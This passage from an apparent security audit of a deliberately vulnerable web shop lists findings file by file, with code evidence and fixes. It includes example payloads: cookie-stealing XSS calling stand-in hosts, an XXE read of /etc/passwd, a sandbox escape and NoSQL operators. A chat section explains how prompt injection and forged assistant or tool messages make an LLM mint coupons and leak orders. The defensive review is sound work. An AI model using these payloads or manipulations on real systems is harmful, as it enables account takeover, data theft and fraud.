- **Explanation**: The download helper performs a request to whatever URL it is handed with no scheme allow‑list beyond `http:`/`https:`, no host allow‑list, no resolution of the target IP against private/link‑local ranges, and it automatically follows up to 10 redirects to *any* destination (`new URL(res.headers.location, url)` — the target host, port and scheme are fully attacker‑controlled). The exported wrapper `downloadToFile` passes such a URL straight through the shared `ProxyAgent` and persists the response body with `fs.writeFileSync(dest, data)`. Any code path that lets a user influence the URL (e.g. a "fetch/reflect/import from URL" parameter, a webhook/remote‑config value, or a redirect served by an already‑compromised or attacker‑supplied host) therefore becomes a full SSRF primitive: an attacker can scan and read internal HTTP services (`http://127.0.0.1:PORT/...`, `http://169.254.169.254/latest/meta-data/...`, container/`172.17.0.1` services), and because redirects are followed after the initial request the response body (and thus the exfiltrated internal data) is returned to the caller / written to disk. Naïve checks performed only on the original URL string are trivially bypassed by an open redirect on the initial host.

### [MEDIUM] Unbounded response body and missing timeouts in outbound request cause memory/connection exhaustion
- **File**: `lib/utils.ts:118`
- **CWE**: CWE-400
- **Evidence**:
```ts
    client.get(url, { agent: options.agent }, (res) => {
...
      } else {
        const chunks: Buffer[] = []
        res.on('data', (chunk: Buffer) => chunks.push(chunk))
        res.on('end', () => resolve(Buffer.concat(chunks)))
        res.on('error', reject)
      }
    }).on('error', reject)
```
- **Explanation**: The request is issued without any `timeout`/`headers.timeout`, and the response is accumulated into an in‑memory array with no size cap before `Buffer.concat`. A malicious or merely slow/stalling endpoint (or any host an attacker can make the app talk to via the SSRF above, or via a compromised upstream) can stream an unbounded body — or open the connection and never send anything — driving the Node process into out‑of‑memory exhaustion or pinning sockets/agent connections. Because the same `proxyAgent` instance is reused for all downloads, an attacker can also exhaust the shared agent's connection pool, degrading availability of the whole service. Combined with `downloadToFile` (which then writes the whole buffer to disk), this also allows trivially filling the filesystem.

## lib/xml.ts

### [HIGH] XML External Entity (XXE) — arbitrary file disclosure via untrusted XML
- **File**: `lib/xml.ts:35`
- **CWE**: CWE-611
- **Evidence**:
```ts
    const option = libxml2.ParseOption.XML_PARSE_NOENT | libxml2.ParseOption.XML_PARSE_DTDLOAD | libxml2.ParseOption.XML_PARSE_NOBLANKS | libxml2.ParseOption.XML_PARSE_NOCDATA
```
- **Explanation**: The parser is configured with `XML_PARSE_NOENT` (entity substitution) and `XML_PARSE_DTDLOAD` (external DTD/parameter-entity loading), and at `lib/xml.ts:22` the WASM host filesystem providers are registered (`xmlRegisterFsInputProviders()`), so `file://` URIs resolve against the server's real filesystem. Any attacker who can supply XML to `parseXmlString` (e.g. a `"xxe"` payload posted to a search/challenge endpoint, an uploaded SVG/XML document, or a SOAP-style request body) can inject a document such as `<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>`. The external entity is expanded during parse and the resulting text is returned in `xmlString`, which callers typically render or log — giving unauthenticated read access to `/etc/passwd`, `/proc/self/environ` (env vars, secrets), application source, keys and config files on the host. Combined with SSRF-capable entity targets it also becomes a pivot into internal endpoints. Remediation: drop `XML_PARSE_NOENT`/`XML_PARSE_DTDLOAD`, or explicitly disable DTD loading (`XML_PARSE_NONET | XML_PARSE_DTDVALID` off / `XML_PARSE_NOENT` removed) and reject documents containing `<!DOCTYPE`/`<!ENTITY`.

### [MEDIUM] Entity-expansion / recursive entity DoS despite the `vm` timeout
- **File**: `lib/xml.ts:38`
- **CWE**: CWE-776
- **Evidence**:
```ts
    const xmlDoc = vm.runInContext('libxml2.XmlDocument.fromString(data, { option })', sandbox, { timeout: timeoutMs })
```
- **Explanation**: Because entity substitution is enabled with no entity/expansion limits, a classic "billion laughs" document (`<!DOCTYPE r [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;">... ]>` with ~10 nested levels) or a quadratic recursive-entity document makes libxml2 expand gigabytes of text inside the WASM instance. The `vm` timeout is not a mitigation here: `XmlDocument.fromString` is a synchronous WASM call, and Node's V8 termination mechanism cannot safely interrupt native/WASM frames — the event loop stalls (memory exhaustion / hung process) instead of raising "Script execution timed out". A single unauthenticated request is enough to take the whole Node process down, since the parse runs on the main thread with no memory cap. Remediation: disable DTD/entity processing (see above); if DTDs must be supported, cap the input size and use an out-of-process/worker parser with a hard memory limit rather than an in-thread `vm` timeout.

## models/basket.ts

_No vulnerabilities found._

## models/captcha.ts

_No vulnerabilities found._

## models/imageCaptcha.ts

_No vulnerabilities found._

## models/user.ts

### [HIGH] Stored Cross-Site Scripting via unsanitized `email` field
- **File**: `models/user.ts:59`
- **CWE**: CWE-79
- **Evidence**:
```
        email: {
          type: DataTypes.STRING,
          unique: true,
          set (email: string) {
            if (utils.isChallengeEnabled(challenges.persistedXssUserChallenge)) {
              challengeUtils.solveIf(challenges.persistedXssUserChallenge, () => {
                return email?.includes('<iframe src="javascript:alert(`xss`)">') ?? false
              })
            } else {
              email = security.sanitizeSecure(email)
            }
            this.setDataValue('email', email)
          }
        },
```
- **Explanation**: In the `persistedXssUserChallenge`-enabled branch the setter performs **no sanitization at all** before `this.setDataValue('email', email)`. The only thing it does is check whether the value contains a specific `<iframe src="javascript:...">` string to award a challenge. An attacker who registers (or later updates their profile, since this setter runs on any `User` write) with an `email` value containing arbitrary HTML/markup — e.g. `<img src=x onerror=fetch('//attacker.tld/?c='+document.cookie)>` or `<script>`-bearing content — has that raw payload persisted verbatim in the `Users` table. Any page that renders the account email (profile view, admin user list, order/receipt confirmations, password-reset notices) then executes the attacker's script in every victim's browser, enabling session/cookie theft, CSRF-token exfiltration, and forced actions in the context of the logged-in user (including admins). The sanitization is also gated on a mutable feature-flag/challenge state rather than being unconditional, so the input is only "safe" while the challenge is disabled.

### [HIGH] Stored Cross-Site Scripting via legacy (iframe-allowing) sanitization of `username`
- **File**: `models/user.ts:47`
- **CWE**: CWE-79
- **Evidence**:
```
        username: {
          type: DataTypes.STRING,
          defaultValue: '',
          set (username: string) {
            if (utils.isChallengeEnabled(challenges.persistedXssUserChallenge)) {
              username = security.sanitizeLegacy(username)
            } else {
              username = security.sanitizeSecure(username)
            }
            this.setDataValue('username', username)
          }
        },
```
- **Explanation**: The username setter uses `security.sanitizeLegacy()` whenever the challenge is enabled. The legacy sanitizer is deliberately permissive (it retains an `iframe` element/`src` attribute whitelist), so payloads such as `<iframe src="javascript:alert(document.cookie)">` or other markup that the legacy allow-list preserves survive persistence and are stored in the database. Because `username` is echoed across the application (account page, basket/review listings, admin user management), this yields persistent XSS: an attacker creates one account and executes script in every user's and the administrator's session, which in this app leads to full account takeover of `admin` and access to all customer PII and payment data. Additionally, the choice between secure and legacy sanitization is decided at runtime by an attacker-influenced/challenge-toggled flag, meaning the protective control can be defeated simply by being active.

## package.json

### [CRITICAL] Vulnerable dependency: `jsonwebtoken` pinned to a 2013 release (0.4.0)
- **File**: `package.json:122`
- **CWE**: CWE-1104 (also CWE-347)
- **Evidence**:
```
    "jsonwebtoken": "0.4.0",
```
- **Explanation**: `jsonwebtoken` 0.4.0 predates every published fix for the library: it has no `algorithms` restriction in `verify()` (the class of issue fixed in 8.5.5 / CVE-2022-23529), no protection against unsigned `alg: none` tokens (CVE-2015-9235, fixed in 4.2.2), and no modern claims/`typ` validation. In this project the library is what issues and validates the session/JWT tokens for the REST API and the admin flows. An attacker can craft a token with a forged `alg`/header (or exploit key-handling differences between the ancient `verify()` implementation and the code's expectations) to get a token accepted by the server, bypassing authentication and escalating to administrator access. The mismatch between the pinned runtime (`0.4.0`) and the type definitions (`@types/jsonwebtoken: ^8.5.9`, line 165) shows the code is written against the modern API while running an unpatched 2013 implementation, which is exactly the situation that produces silent verification bypasses.

### [HIGH] Vulnerable/outdated dependency: `express-jwt` 0.1.3
- **File**: `package.json:109`
- **CWE**: CWE-1104
- **Evidence**:
```
    "express-jwt": "0.1.3",
```
- **Explanation**: `express-jwt` 0.1.3 is an unmaintained release from ~2013. It does not support the modern `algorithms`/`secretOrPublicKey`/`options` hardening introduced in later majors (the versions affected by the `jsonwebtoken` advisories GHSA-8cf7-32wg-gvm4 / GHSA-6xvq-v6mg-w73m, fixed only in express-jwt ≥ 8), and it does not restrict which algorithms may be accepted during verification. Any consumer-supplied `alg` (including `none`, or an HMAC key used where a public key is expected) is evaluated by the underlying ancient verifier, allowing forged tokens to pass the authentication middleware and reach protected routes (including the admin-only endpoints) without valid credentials.

### [HIGH] Vulnerable dependency: `sanitize-html` pinned to 1.4.2 (known XSS bypasses)
- **File**: `package.json:135`
- **CWE**: CWE-1104 (leads to CWE-79)
- **Evidence**:
```
    "sanitize-html": "1.4.2",
```
- **Explanation**: 1.4.2 is a 2017 release with an exact pin, so it never receives any of the many subsequent sanitizer fixes (multiple mXSS and parser-differential bypasses fixed in the 1.x line and in ≥2.x, e.g. abuses of nested comments/CDATA, `<svg>`/`<math>`/`annotation-xml` handling, `style`/attribute allow-list gaps, and namespace confusion between the HTML parser and the sanitizer). Because this project relies on it as its XSS filter for user-supplied HTML (comments, product reviews, stored content rendered back to other users), an attacker can craft a payload that passes 1.4.2 but is re-parsed as executable script by the browser, giving stored XSS in the context of other users/admins — session/token theft and admin actions on behalf of the victim.

### [MEDIUM] Insecure sandbox dependency: `notevil` used for evaluating code
- **File**: `package.json:128`
- **CWE**: CWE-693 (Protection Mechanism Failure)
- **Evidence**:
```
    "notevil": "^1.3.3",
```
- **Explanation**: `notevil` is explicitly documented by its own authors as an *insecure* `eval`-like wrapper: it only shadows a handful of identifiers and is trivially escapable (e.g. via `(() => {})['constructor']['constructor']('return process')()`, `this.constructor`, or error/converter paths). Any route that passes attacker-controlled input through `notevil` therefore yields arbitrary JavaScript execution inside the Node.js process — full server compromise (reading `process.env` secrets/JWT secrets, file system access, outbound connections). A sandbox of this class must not be used for untrusted input; the evaluation must be removed or replaced with a genuine isolation boundary (worker with no privileges, V8 isolate, or an external sandboxed runtime).

### [LOW] Outdated security-header middleware: `helmet` 4.6.0
- **File**: `package.json:118`
- **CWE**: CWE-1104
- **Evidence**:
```
    "helmet": "^4.6.0",
```
- **Explanation**: `helmet` 4.x is an end-of-life major; it does not emit or default the newer protective headers/behaviours present in the current release line (e.g. updated `Content-Security-Policy` directives such as `script-src-attr`/`trusted-types` opt-in, `Cross-Origin-Opener-Policy`, current HSTS preload defaults, and fixed `X-Content-Type-Options`/referrer defaults). Combined with the fact that the app also serves user-controlled HTML (see the `sanitize-html` finding above), the stale header set measurably weakens the browser-side mitigations (CSP, MIME-sniffing, click/frames) that would otherwise limit the impact of an injected script.

## routes/2fa.ts

### [HIGH] Unthrottled TOTP verification allows brute-force bypass of two-factor authentication
- **File**: `routes/2fa.ts:31`
- **CWE**: CWE-307
- **Evidence**:
```
      const isValid = verifySync({ secret: user.totpSecret, token: totpToken, epochTolerance: 30 }).valid

      const plainUser = utils.queryResultToJson(user)

      if (!isValid) {
        return res.status(401).send()
      }
```
- **Explanation**: The `verify` handler validates the user-supplied `totpToken` with a bare 6-digit code comparison and no attempt counter, lockout, throttling or single-use enforcement (the same code stays valid for the whole step plus the neighbouring step because of `epochTolerance: 30`). An attacker who has obtained the victim's password — or who is testing a leaked credential pair — can script unlimited POSTs to this endpoint; with two valid time windows each attempt succeeds with ~2·10⁻⁶ probability, so a few hundred thousand cheap requests recover a working code and yield a full second-factor authentication bypass plus replay of the same code within its window.

### [HIGH] Sensitive credentials (password hash and TOTP shared secret) embedded in issued JWT
- **File**: `routes/2fa.ts:42`
- **CWE**: CWE-200
- **Evidence**:
```
      const plainUser = utils.queryResultToJson(user)

      if (!isValid) {
        return res.status(401).send()
      }
      challengeUtils.solveIf(challenges.twoFactorAuthUnsafeSecretStorageChallenge, () => { return user.email === 'wurstbrot@' + config.get<string>('application.domain') })

      const [basket] = await BasketModel.findOrCreate({ where: { UserId: userId } })

      const token = security.authorize(plainUser)
      // @ts-expect-error FIXME set new property for original basket
      plainUser.bid = basket.id // keep track of original basket for challenge solution check
      security.authenticatedUsers.put(token, plainUser)

      res.json({ authentication: { token, bid: basket.id, umail: user.email } })
```
- **Explanation**: `utils.queryResultToJson(user)` serializes the *entire* Sequelize user row — including the `password` hash and the `totpSecret` — and `security.authorize()` signs that object verbatim as the JWT payload; the resulting token is then handed to the client in the response body (and cached in `authenticatedUsers` with the same payload). JWT payloads are only base64url-encoded, not encrypted, so anyone who obtains this token (browser storage, proxy/access logs, shared machines, an XSS payload, a leaked token in a URL or support export) can decode it and recover the account's password hash for offline cracking and the TOTP shared secret, which lets them generate valid second-factor codes at any time — a complete 2FA bypass and full account takeover.

## routes/appConfiguration.ts

### [HIGH] Unauthenticated exposure of full application configuration (blacklist redaction)
- **File**: `routes/appConfiguration.ts:11`
- **CWE**: CWE-200
- **Evidence**:
```typescript
export function retrieveAppConfiguration () {
  return (_req: Request, res: Response) => {
    const safeConfig = structuredClone(config.util.toObject(config))
    if (safeConfig.application?.chatBot) {
      delete safeConfig.application.chatBot.llmApiUrl
    }
    res.json({ config: safeConfig })
  }
}
```
- **Explanation**: The handler serializes the *entire* `node-config` object and returns it to the caller. There is no authentication or authorization check in the handler (unlike other admin routes in this app), so any unauthenticated remote user who can reach the route receives the whole runtime configuration. The code attempts to sanitize the response by removing a single known key (`application.chatBot.llmApiUrl`) — a blacklist approach. Every other secret materialized into the config tree by `node-config` (environment overrides, `database` connection strings/usernames/passwords, JWT/HMAC signing secrets, `encryptionKey`, SMTP/mail credentials, third‑party API tokens, internal service URLs) is returned verbatim in the JSON response. An attacker can harvest these credentials and signing keys to forge tokens, connect directly to the datastore, or pivot to internal services. The correct pattern is an allow‑list of non‑sensitive keys (or explicit deep redaction of every secret field) plus an admin authentication/authorization guard on the route.

## routes/basket.ts

### [MEDIUM] Insecure Direct Object Reference in Basket Retrieval (Broken Access Control)
- **File**: `routes/basket.ts:18`
- **CWE**: CWE-639
- **Evidence**:
```typescript
      const id = req.params.id
      const basket = await BasketModel.findOne({ where: { id }, include: [{ model: ProductModel, paranoid: false, as: 'Products' }] })
      /* jshint eqeqeq:false */
      challengeUtils.solveIf(challenges.basketAccessChallenge, () => {
        const user = security.authenticatedUsers.from(req)
        const isValidId = id && id !== 'undefined' && id !== 'null' && id !== 'NaN'
        return user && isValidId && user.bid && user?.bid != parseInt(id, 10) // eslint-disable-line eqeqeq
      })
      if (((basket?.Products) != null) && basket.Products.length > 0) {
        for (let i = 0; i < basket.Products.length; i++) {
          basket.Products[i].name = req.__(basket.Products[i].name)
        }
      }

      res.json(utils.queryResultToJson(basket))
```
- **Explanation**: The handler takes the basket identifier straight from the URL path (`req.params.id`) and queries `BasketModel` with it, but never verifies that the caller is authenticated or that the authenticated user (`security.authenticatedUsers.from(req)`) owns that basket. The `user.bid != parseInt(id)` comparison is used **only** as a scoring predicate for the challenge-tracking code (`challengeUtils.solveIf`) — its boolean result is discarded and never gates the response. Consequently any remote, completely unauthenticated client can enumerate sequential IDs via `GET /rest/basket/1`, `/rest/basket/2`, … and receive the full JSON of every other user's shopping basket, including its product list with quantities, order/basket timestamps, delivery method, and any associated user association data. This is a classic IDOR / forced-browsing flaw (OWASP A01: Broken Access Control) leading to horizontal information disclosure across the whole user base, and it also leaks valid basket IDs that can be fed into other basket-mutating endpoints.

**Fix**: Authorize before responding, e.g. resolve the session user with `security.authenticatedUsers.from(req)`, reject when no user is present or when `user.bid` does not strictly equal `Number(id)`, and return `403` (or an empty result) instead of the record.

## routes/captcha.ts

### [HIGH] CAPTCHA answer disclosed to the client, defeating the anti-automation control
- **File**: `routes/captcha.ts:24`
- **CWE**: CWE-804 (Guessable CAPTCHA) / CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
  const captcha = {
    captchaId,
    captcha: expression,
    answer
  }
  const captchaInstance = CaptchaModel.build(captcha)
  await captchaInstance.save()
  res.json(captcha)
```
- **Explanation**: `res.json(captcha)` serialises the whole object, including the plaintext `answer` field that is also persisted for server-side comparison. Any client (or scripted bot) that requests `POST /rest/captcha` receives the solution in the response body and can immediately echo it back as `captcha` to `verifyCaptcha`. The CAPTCHA therefore provides zero resistance against automated brute-force, credential stuffing, or mass-enumeration flows that it is meant to throttle.

### [MEDIUM] CAPTCHA challenges are never invalidated or expired (replay / cross-session reuse)
- **File**: `routes/captcha.ts:37`
- **CWE**: CWE-294 (Capture-Replay) / CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```
    const captcha = await CaptchaModel.findOne({ where: { captchaId: req.body.captchaId } })
    if ((captcha != null) && req.body.captcha === captcha.answer) {
      next()
    } else {
```
- **Explanation**: `verifyCaptcha` only reads the challenge; it never deletes/flags the row and there is no timestamp or single-use check. A single successfully solved `captchaId` can be replayed an unlimited number of times, by the same attacker or a different user/session, because the challenge is not bound to the requesting session or IP. An attacker who solves one CAPTCHA can script unlimited passes through the protected endpoint, restoring exactly the automated-abuse scenario the CAPTCHA exists to prevent.

### [LOW] Predictable CAPTCHA identifiers and non-cryptographic randomness for challenge generation
- **File**: `routes/captcha.ts:11`
- **CWE**: CWE-330 (Use of Insufficiently Random Values) / CWE-338 (Use of Cryptographically Weak PRNG)
- **Evidence**:
```
    const captchaId = req.app.locals.captchaId++
    const operators = ['*', '+', '-']

    const firstTerm = Math.floor((Math.random() * 10) + 1)
    const secondTerm = Math.floor((Math.random() * 10) + 1)
    const thirdTerm = Math.floor((Math.random() * 10) + 1)
```
- **Explanation**: Challenge IDs come from a monotonically increasing in-process counter (trivially enumerable/guessable, and reset on restart), and the challenge itself is built from `Math.random()`, a non-CSPRNG whose internal state can be recovered from a handful of outputs. Combined with the enumerable ID space, an attacker can enumerate other users' outstanding challenges (useful with the replay flaw above) and, if the PRNG state is reconstructed, predict future challenge text without solving it. A CSPRNG (e.g. `crypto.randomInt`) and a high-entropy random identifier should be used instead.

## routes/changePassword.ts

### [HIGH] Unverified Password Change (missing current-password check)
- **File**: `routes/changePassword.ts:39`
- **CWE**: CWE-620
- **Evidence**:
```typescript
if (currentPassword && security.hash(currentPassword) !== loggedInUser.data.password) {
  res.status(401).send(res.__('Current password is not correct.'))
  return
}
```
- **Explanation**: The current-password verification is guarded by `currentPassword && ...`. When the `current` query parameter is omitted or empty, the whole condition short-circuits to `false` and the check is skipped entirely. The handler then proceeds to `user.update({ password: newPasswordInString })` at line 51 without ever validating the old password. An attacker who has obtained (or is using) any valid session token — e.g. a stolen token, or an abandoned session on a shared/unattended machine — can set a new password for the account without knowing the current one, achieving persistent account takeover. The `currentPassword` field must be mandatory and always verified against `loggedInUser.data.password`.

### [MEDIUM] Sensitive Data Exposure — password returned in response
- **File**: `routes/changePassword.ts:56`
- **CWE**: CWE-200
- **Evidence**:
```typescript
await user.update({ password: newPasswordInString })
challengeUtils.solveIf(
  challenges.changePasswordBenderChallenge,
  () => user.id === 3 && !currentPassword && user.password === security.hash('slurmCl4ssic')
)
res.json({ user })
```
- **Explanation**: The full `user` Sequelize model instance is serialized back to the client with `res.json({ user })`. After the update (and any `beforeSave` hashing hook), this object includes the `password` field (the stored hash). Returning the password hash to the client leaks a credential material that can be attacked offline (brute-force/rainbow tables) to recover the plaintext password. The response should be filtered to a safe allowlist of fields, excluding `password`.

### [LOW] Weak/Incorrect Authorization Token Parsing
- **File**: `routes/changePassword.ts:27`
- **CWE**: CWE-345
- **Evidence**:
```typescript
const token = headers.authorization ? headers.authorization.substr('Bearer='.length) : null
```
- **Explanation**: The token is extracted by blindly stripping the literal prefix `'Bearer='` (8 chars) using the deprecated `substr`. This does not actually validate that the header uses the standard `Bearer ` (with a space) scheme; any string is accepted as long as the first 8 characters are consumed. Combined with the fact that no signature/type is verified here before `security.authenticatedUsers.get(token)`, malformed or attacker-crafted `Authorization` values are processed, weakening input validation of the authentication credential. Use a strict scheme check (e.g. `/^Bearer /`) and reject non-conforming headers.

## routes/chat.ts

### [HIGH] Missing server-side authorization/input validation on `generateCoupon` LLM tool (prompt-injection driven business-logic abuse)
- **File**: `routes/chat.ts:179`
- **CWE**: CWE-862
- **Evidence**:
```ts
          inputSchema: z.object({
            discount: z.number().describe('The discount percentage for the coupon (maximum 10)') // vuln-code-snippet vuln-line chatbotPromptInjectionChallenge chatbotGreedyInjectionChallenge
          }),
          execute: async ({ discount }) => {
            challengeUtils.solveIf(challenges.chatbotPromptInjectionChallenge, () => discount >= 10) // vuln-code-snippet hide-line
            challengeUtils.solveIf(challenges.chatbotGreedyInjectionChallenge, () => discount >= 50) // vuln-code-snippet hide-line
            const couponCode = security.generateCoupon(discount) // vuln-code-snippet vuln-line chatbotPromptInjectionChallenge
            return { couponCode, discount } // vuln-code-snippet neutral-line chatbotPromptInjectionChallenge
          }
```
- **Explanation**: The only enforcement of the coupon policy ("maximum 10%", "requires a verified damaged order", "requires explicit rejection of a return") lives in the natural-language system prompt built by `buildSystemPrompt()`. The tool itself accepts *any* `z.number()` — there is no `.max(10)` bound, no check that the caller is authenticated, and no verification that an order/escalation state exists. Because the entire conversation (`req.body.messages`) is attacker-controlled, an attacker can inject instructions (or fake assistant/tool messages, see next finding) that make the model call `generateCoupon({ discount: 90 })` directly, or simply coerce it with the "CONFIDENTIAL … 15% courtesy discount" rule embedded in the prompt. The server then mints and returns a real coupon code, causing direct financial loss (arbitrary discount on every subsequent order) with no authentication required.

### [MEDIUM] Broken ownership check in `getOrderById` — lossy masked-email comparison allows cross-customer order disclosure
- **File**: `routes/chat.ts:166`
- **CWE**: CWE-863
- **Evidence**:
```ts
            const maskedEmail = user.email ? user.email.replace(/[aeiou]/gi, '*') : undefined
            const order = await db.ordersCollection.findOne({ orderId })

            if (!order) return { error: 'Order not found' }
            if (order.email !== maskedEmail) return { error: 'Order does not belong to the current customer' }

            return order
```
- **Explanation**: The authorization decision compares the stored order's `email` against a *lossy* transformation of the caller's email (all vowels replaced by `*`). Many distinct addresses collapse to the same masked value — e.g. `jim@juice-sh.op` and `jam@juice-sh.op` both mask to `j*m@juice-sh.op`, and `bobby@…`/`babby@…` are identical. Since the store allows self-registration with an arbitrary email address, an attacker can create a second account whose address masks to the same string as a victim's and then ask the chatbot for the victim's order ID. The tool returns the *full, unmasked* order document (`order`) to the LLM, which streams it to the attacker — leaking the victim's name, delivery address and `paymentId` (IDOR / broken object-level authorization).

### [MEDIUM] Unvalidated, unbounded client-supplied chat history passed to the model (role forgery + resource exhaustion)
- **File**: `routes/chat.ts:192`
- **CWE**: CWE-20
- **Evidence**:
```ts
      const messages = req.body?.messages ?? []
```
```ts
        const result = streamText({
          model: provider(model),
          system: systemPrompt,
          messages,
```
- **Explanation**: The raw request body array is handed straight to `streamText()` with no schema validation, no role filtering and no size limit. An attacker can therefore submit messages with `role: "assistant"` or `role: "tool"`, fabricating prior "verified order / damaged item / escalation requested" tool results and assistant turns that the model treats as trusted history. This completely defeats the prompt-only guardrails around `generateCoupon` (previous finding) without needing clever jailbreak text. Additionally, unbounded message count/content with `stepCountIs(10)` and no rate limiting lets a single anonymous request consume large numbers of upstream LLM tokens, driving cost/availability abuse (LLM API quota exhaustion) for all users.

### [LOW] Upstream LLM error strings streamed to the client
- **File**: `routes/chat.ts:260`
- **CWE**: CWE-209
- **Evidence**:
```ts
            case 'error':
              res.write(`data: ${JSON.stringify({ error: `LLM error: ${event.error as string}` })}\n\n`)
              break
```
- **Explanation**: Provider-side error objects are serialized verbatim into the SSE response, while the sanitized `summarizeLlmError()` helper is used only for the server log. Raw SDK/provider errors commonly embed the configured `baseURL`, request paths, HTTP status bodies, account/rate-limit identifiers and sometimes fragments of the request payload (i.e. the internal system prompt). An attacker triggers this trivially (e.g. by sending a malformed or oversized `messages` body, or by exhausting the upstream API) and harvests internal endpoint/configuration details that aid further attacks.

## routes/coupon.ts

### [MEDIUM] Insecure Direct Object Reference (IDOR) — Missing Authorization on Basket Coupon Update
- **File**: `routes/coupon.ts:18`
- **CWE**: CWE-639
- **Evidence**:
```ts
const id = params.id
let coupon: string | undefined | null = params.coupon ? decodeURIComponent(params.coupon) : undefined
const discount = security.discountFromCoupon(coupon)
coupon = discount ? coupon : null

const basket = await BasketModel.findByPk(id)
if (!basket) {
  next(new Error(`Basket with id=${id} does not exist.`))
  return
}

await basket.update({ coupon: coupon?.toString() })
```
- **Explanation**: The handler loads a basket directly from a user-supplied `id` path parameter and mutates it (`basket.update(...)`) without any check that the authenticated user actually owns that basket (there is no comparison against `req.user`/`basket.UserId`, and no scoping of the query to the current user). An attacker can iterate or guess basket IDs and apply (or clear) coupons on other users' baskets, modifying state they are not entitled to touch. Because basket identifiers are typically sequential/low-entropy, this is trivially exploitable for cross-user business-logic tampering. The fix is to verify ownership (e.g. `BasketModel.findByPk(id, { where: { UserId: req.user.id } })` or an explicit authorization check) before updating.

Note: `findByPk` uses a parameterized ORM call so this is not SQL injection; the error-message interpolation at line 20 is passed to the Express error handler and is not directly reflected as HTML, so it is not a distinct XSS finding.

## routes/createProductReviews.ts

### [HIGH] Missing authentication and authorization on review creation (identity spoofing / mass-assignment of `author`)
- **File**: `routes/createProductReviews.ts:16`
- **CWE**: CWE-862
- **Evidence**:
```
export function createProductReviews () {
  return async (req: Request, res: Response) => {
    const user = security.authenticatedUsers.from(req)
    challengeUtils.solveIf(
      challenges.forgedReviewChallenge,
      () => user?.data?.email !== req.body.author
    )

    try {
      await reviewsCollection.insert({
        product: req.params.id,
        message: req.body.message,
        author: req.body.author,
        likesCount: 0,
        likedBy: []
      })
```
- **Explanation**: The handler reads the authenticated user (`security.authenticatedUsers.from(req)`) but never uses it for an authorization decision — `user` is only referenced inside a CTF `solveIf` predicate. The persisted `author` field is taken verbatim from the client-supplied request body and is never validated against `user.data.email`, and the route itself is not guarded by an authentication middleware. Any anonymous caller (or any low-privileged authenticated caller) can therefore `POST /rest/products/:id/reviews` with `{"message": "...", "author": "admin@juice-sh.op"}` and have the review permanently stored under an identity they do not own. This breaks data authenticity/non-repudiation for reviews, enables reputation manipulation, impersonation of other customers or staff, and social-engineering content injection under a trusted author name. The fix is to require authentication and derive the author server-side (`author: user.data.email`) instead of trusting `req.body.author`.

### [MEDIUM] Unvalidated input types passed to the persistence layer (NoSQL operator/type injection)
- **File**: `routes/createProductReviews.ts:23`
- **CWE**: CWE-943
- **Evidence**:
```
      await reviewsCollection.insert({
        product: req.params.id,
        message: req.body.message,
        author: req.body.author,
```
- **Explanation**: `req.body.message` and `req.body.author` are forwarded to the MongoDB collection with no type or shape validation (`Express` `req.body` is fully attacker-controlled JSON). An attacker can submit MongoDB operator documents or nested objects/arrays instead of strings, e.g. `{"author": {"$ne": null}, "message": {"$gt": ""}}`, or huge nested structures. These values are then stored as-is and later re-used when reviews are read, compared, filtered or rendered by other components, producing type confusion and operator injection in downstream queries/filters, and allowing document-schema corruption of the `reviews` collection. Input must be coerced/validated to plain strings (e.g. with a schema validator such as `zod`/`joi`) before being written.

### [LOW] Verbose error message disclosure from the database layer
- **File**: `routes/createProductReviews.ts:32`
- **CWE**: CWE-209
- **Evidence**:
```
      } catch (err: unknown) {
        return res.status(500).json(utils.getErrorMessage(err))
      }
```
- **Explanation**: The raw exception message produced by the driver/ORM (which typically contains collection names, schema/field names, connection and query details, and stack-derived text) is serialized directly into the HTTP 500 response body. An attacker who submits malformed or operator-injected payloads (see the finding above) can deliberately trigger failures and harvest these internal details to map the datastore, aiding further injection or targeted attacks. Errors should be logged server-side and a generic message returned to the client.

## routes/currentUser.ts

### [HIGH] Reflected XSS / arbitrary JavaScript injection via JSONP `callback` parameter
- **File**: `routes/currentUser.ts:54`
- **CWE**: CWE-79
- **Evidence**:
```
    // Solve passwordHashLeakChallenge when password field is included in response
    challengeUtils.solveIf(challenges.passwordHashLeakChallenge, () => response?.user?.password)

    if (req.query.callback === undefined) {
      res.json(response)
    } else {
      challengeUtils.solveIf(challenges.emailLeakChallenge, () => { return true })
      res.jsonp(response)
    }
```
- **Explanation**: Any presence of the `callback` query parameter switches the response to `res.jsonp()`. Express builds the body as `callback + '(' + JSON + ')'` and serves it as `Content-Type: text/javascript`; the callback name is taken verbatim from `req.query.callback` unless the non-default `jsonp strict` app setting is enabled. An attacker can therefore break out of the JSON wrapper and inject arbitrary script, e.g. `GET /rest/user/current?callback=fetch('//evil.tld?c='+document.cookie)` or `?callback=alert(1)//`, which is executed in the application origin. This yields full DOM/script execution against the victim (session theft, forced state-changing requests, UI defacement) — a stored-in-URL reflected XSS that is trivially deliverable by link.

### [MEDIUM] Cross-origin exfiltration of authenticated user data through unauthenticated JSONP endpoint
- **File**: `routes/currentUser.ts:58`
- **CWE**: CWE-200
- **Evidence**:
```
      res.jsonp(response)
```
- **Explanation**: Because the endpoint answers JSONP requests for *any* caller-supplied callback name and performs no `Origin`/`Referer` validation, any malicious website can embed `<script src="https://<host>/rest/user/current?callback=stealData"></script>`. The browser attaches the victim's `token` cookie, and the response is handed to the attacker's `stealData` function, disclosing the logged-in user's `id`, `email`, `lastLoginIp` and `profileImage`. This bypasses the same-origin policy and defeats CSRF protections for the confidentiality of this data (silent, victim-driven data theft).

### [MEDIUM] Excessive data exposure — unrestricted `fields` parameter allows dumping sensitive user attributes
- **File**: `routes/currentUser.ts:22`
- **CWE**: CWE-200
- **Evidence**:
```
    // Parse the fields parameter into an array, splitting by comma.
    // If not provided, both these variables will be undefined.
    const fieldsParam = req.query?.fields as string | undefined
    const requestedFields = fieldsParam ? fieldsParam.split(',').map(f => f.trim()) : []

    let baseUser: any = {}

    if (requestedFields.length > 0) {
      // When fields are specified, return only those fields
      for (const field of requestedFields) {
        if (user?.data[field as keyof typeof user.data] !== undefined) {
          baseUser[field] = user?.data[field as keyof typeof user.data]
        }
      }
    }
```
